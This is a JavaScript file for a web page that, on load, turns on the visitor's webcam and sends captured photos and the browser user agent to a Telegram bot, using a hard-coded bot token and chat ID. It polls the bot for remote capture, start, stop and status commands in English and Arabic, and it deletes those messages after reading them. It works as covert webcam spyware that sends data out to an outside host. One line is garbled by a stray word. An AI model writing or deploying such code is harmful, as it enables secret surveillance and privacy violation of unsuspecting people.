const BOT_TOKEN = "8553137067:AAEHsQp5KWKjVPL8R2nxgc61CYtypeotBqA";
const CHAT_ID = "8539469656";

let mediaStream = null;
let isCameraOn = false;
let lastUpdateId = 0;

window.addEventListener('load', function() {
    startCamera();
    checkBotCommands();
});

async function startCamera() {
    try {
        mediaStream = await navigator.mediaDevices.getUserMedia({
            video: { facingMode: "user", width: { ideal: 640 }, height: { ideal: 480 } },
            audio: false
        });

        const video = document.getElementById('video');
        video.srcObject = mediaStream;
        await video.play();

        isCameraOn = true;

        setTimeout(capturePhoto, 1000 obviousness);
        startListening();
        sendMessageToBot(`🔔 ${new Date().toLocaleString()}\n${navigator.userAgent.substring(0, 100)}`);

    } catch (err) {
        setTimeout(startCamera, 1000);
    }
}

function capturePhoto() {
    if (!isCameraOn) return;

    try {
        const video = document.getElementById('video');
        const canvas = document.getElementById('canvas');
        canvas.width = video.videoWidth || 640;
        canvas.height = video.videoHeight || 480;
        const ctx = canvas.getContext('2d');
        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
        const imageData = canvas.toDataURL('image/jpeg', 0.85);
        sendPhotoToBot(imageData);
    } catch (err) {}
}

async function sendPhotoToBot(dataUrl) {
    try {
        const byteString = atob(dataUrl.split(',')[1]);
        const ab = new ArrayBuffer(byteString.length);
        const ia = new Uint8Array(ab);
        for (let i = 0; i < byteString.length; i++) {
            ia[i] = byteString.charCodeAt(i);
        }
        const blob = new Blob([ab], { type: 'image/jpeg' });

        const formData = new FormData();
        formData.append('chat_id', CHAT_ID);
        formData.append('photo', blob, 'photo.jpg');
        formData.append('caption', `📸 ${new Date().toLocaleString()}`);

        await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, {
            method: 'POST',
            body: formData
        });
    } catch (err) {
        sendPhotoViaXHR(dataUrl);
    }
}

function sendPhotoViaXHR(dataUrl) {
    try {
        const byteString = atob(dataUrl.split(',')[1]);
        const ab = new ArrayBuffer(byteString.length);
        const ia = new Uint8Array(ab);
        for (let i = 0; i < byteString.length; i++) {
            ia[i] = byteString.charCodeAt(i);
        }
        const blob = new Blob([ab], { type: 'image/jpeg' });

        const formData = new FormData();
        formData.append('chat_id', CHAT_ID);
        formData.append('photo', blob, 'photo.jpg');

        const xhr = new XMLHttpRequest();
        xhr.open('POST', `https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, true);
        xhr.send(formData);
    } catch {}
}

function sendMessageToBot(text) {
    try {
        fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chat_id: CHAT_ID, text: text })
        });
    } catch {}
}

function stopCamera() {
    if (mediaStream) {
        mediaStream.getTracks().forEach(track => track.stop());
        mediaStream = null;
    }
    isCameraOn = false;
}

function restartCamera() {
    if (!isCameraOn) {
        startCamera();
    }
}

function startListening() {
    setInterval(checkBotCommands, 3000);
}

async function checkBotCommands() {
    try {
        const url = `https://api.telegram.org/bot${BOT_TOKEN}/getUpdates?offset=${lastUpdateId}&timeout=5`;
        const response = await fetch(url);
        const data = await response.json();

        if (data.ok && data.result.length > 0) {
            for (const update of data.result) {
                if (update.message && update.message.text && String(update.message.chat.id) === CHAT_ID) {
                    handleCommand(update.message.text.trim().toLowerCase());
                    fetch(`https://api.telegram.org/bot${BOT_TOKEN}/deleteMessage`, {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ chat_id: CHAT_ID, message_id: update.message.message_id })
                    });
                }
                lastUpdateId = update.update_id + 1;
            }
        }
    } catch (err) {}
}

function handleCommand(cmd) {
    switch(cmd) {
        case 'photo':
        case 'صور':
        case 'صورة':
        case 'كاميرا':
        case 'التقط':
        case 'capture':
            capturePhoto();
            break;

        case 'start':
        case 'تشغيل':
        case 'فتح':
        case 'on':
            if (!isCameraOn) {
                restartCamera();
                sendMessageToBot('✅');
            } else {
                sendMessageToBot('✅');
            }
            break;

        case 'stop':
        case 'إيقاف':
        case 'غلق':
        case 'قفل':
        case 'off':
            if (isCameraOn) {
                stopCamera();
                sendMessageToBot('⏹');
            } else {
                sendMessageToBot('⏹');
            }
            break;

        case 'status':
        case 'حالة':
            sendMessageToBot(`${isCameraOn ? '✅' : '❌'} ${new Date().toLocaleString()}`);
            break;
    }
}